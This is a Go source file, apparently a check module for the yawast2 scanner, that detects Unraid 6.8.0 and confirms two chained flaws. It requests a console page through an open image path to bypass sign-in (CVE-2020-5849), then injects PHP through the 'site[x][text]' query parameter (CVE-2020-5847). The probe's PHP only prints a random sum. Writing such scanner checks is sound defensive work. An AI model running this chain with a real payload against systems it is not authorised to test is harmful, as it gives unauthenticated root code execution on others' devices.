package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Unraid{}) }

const (
	ruleUnraidBypass = "app.unraid.cve-2020-5849"
	ruleUnraidExec   = "app.unraid.cve-2020-5847"
	// unraidOpen starts with the path of an image open to everyone.
	unraidOpen = "/webGui/images/green-on.png/"
)

var (
	unraidLogin   = regexp.MustCompile(`(?i)<title>[^<]*/Login</title>`)
	unraidVersion = regexp.MustCompile(`\sVersion:\s*(\d+\.\d+\.\d+[^&\s<]*)`)
)

// Unraid checks the NAS system Unraid (6.8.0) for two flaws that together
// run commands as root with no sign-in:
//
//   - CVE-2020-5849: what needs no sign-in is decided by how the path
//     starts, so a path under an open image's is a page of the console. It
//     shows the version; the page asked for plainly goes to the sign-in.
//   - CVE-2020-5847: that page takes any of its variables from the query,
//     among them the pages it's made of, whose text is PHP. The probe's
//     prints the sum of two random numbers.
//
// Validated on the web interface of 6.8.0, and 6.8.1 (fixed), in
// test/labs/unraid.
type Unraid struct{}

func (Unraid) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.unraid",
		Name: "Unraid sign-in bypass and code execution (CVE-2020-5849, CVE-2020-5847)",
		Description: "On Unraid, asks for a console page through the path of an image open to everyone, and has it print the sum " +
			"of two random numbers with PHP given in the query.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "unraid", "nas", "device", "auth-bypass", "rce"},
		Rules:         []string{ruleUnraidBypass, ruleUnraidExec},
	}
}

func (Unraid) Run(ctx context.Context, env *engine.Env) error {
	unraid := false
	for _, ex := range pages(env) {
		unraid = unraid || (isHTML(ex) && unraidLogin.Match(ex.Body) && bytes.Contains(ex.Body, []byte("/webGui/")))
	}
	if !unraid {
		return nil
	}
	at := env.Target.ResolveReference(&url.URL{Path: unraidOpen}).String()
	ex, err := env.HTTP.Get(ctx, at)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return err
	}
	m := unraidVersion.FindSubmatch(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Highlight = strings.TrimSpace(string(m[0]))
	ev.Data = map[string]string{"version": string(m[1]), "shown": "a page of the console, with Unraid's version, was given with no sign-in, " +
		"through a path under an image's"}
	env.Emit(finding.Finding{RuleID: ruleUnraidBypass, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: at, Method: http.MethodGet}, Evidence: ev})

	prefix := "yw" + strings.ToLower(inject.Letters(6))
	x, y := inject.Number(100000, 499999), inject.Number(100000, 499999)
	code := `<?php echo "` + prefix + `",` + strconv.Itoa(x) + "+" + strconv.Itoa(y) + "; ?>"
	sum := prefix + strconv.Itoa(x+y)
	ex, err = env.HTTP.Get(ctx, at+"?"+url.Values{"path": {"x"}, "site[x][text]": {code}}.Encode())
	if err != nil || !bytes.Contains(ex.Body, []byte(sum)) {
		return err
	}
	ev = ex.Evidence()
	ev.Payload, ev.Highlight = code, sum
	ev.Data = map[string]string{"shown": "PHP given in the query printed " + sum + ", the sum of the two numbers in it, with no sign-in"}
	env.Emit(finding.Finding{RuleID: ruleUnraidExec, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: at, Method: http.MethodGet, Parameter: "site[x][text]", ParameterIn: "query"}, Evidence: ev})
	return nil
}
